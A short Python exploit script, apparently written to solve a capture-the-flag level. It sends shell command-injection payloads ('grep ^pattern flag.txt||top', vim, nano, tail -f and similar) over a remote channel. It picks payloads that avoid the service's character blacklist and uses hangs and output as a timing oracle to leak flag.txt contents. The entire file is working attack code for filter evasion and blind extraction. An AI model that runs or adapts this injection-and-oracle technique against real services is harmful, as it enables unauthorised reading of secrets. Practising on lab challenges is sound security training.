#!/usr/bin/env python3
import re

import solve_level4_timing_oracle as o

for hang in ["top", "vi", "vim", "nano", "python3 -m pty", "more flag.txt", "tail -f nofile"]:
    payload = f"grep ^ZZZ flag.txt||{hang}"
    if re.search(r"[bdksc'/<>&$]", payload):
        print("SKIP", hang)
        continue
    old_query = o.query
    def query_with_hang(pattern, ignore_case=True, timeout=1.4, hang=hang):
        opt = "-i " if ignore_case else ""
        p = f"grep {opt}^{pattern} flag.txt||{hang}"
        client, chan = o.connect()
        chan.send(p + "\n")
        import time
        end = time.time() + timeout
        text = ""
        matched = False
        while time.time() < end:
            while chan.recv_ready():
                text += chan.recv(8192).decode("utf-8", "replace")
                if p in text and "Command executed" in text.split(p, 1)[-1]:
                    matched = True
                    break
            if matched:
                break
            time.sleep(0.03)
        chan.close()
        client.close()
        return matched, text, p
    ok, text, p = query_with_hang("ZZZ")
    print(hang, ok, repr(text[-120:]))
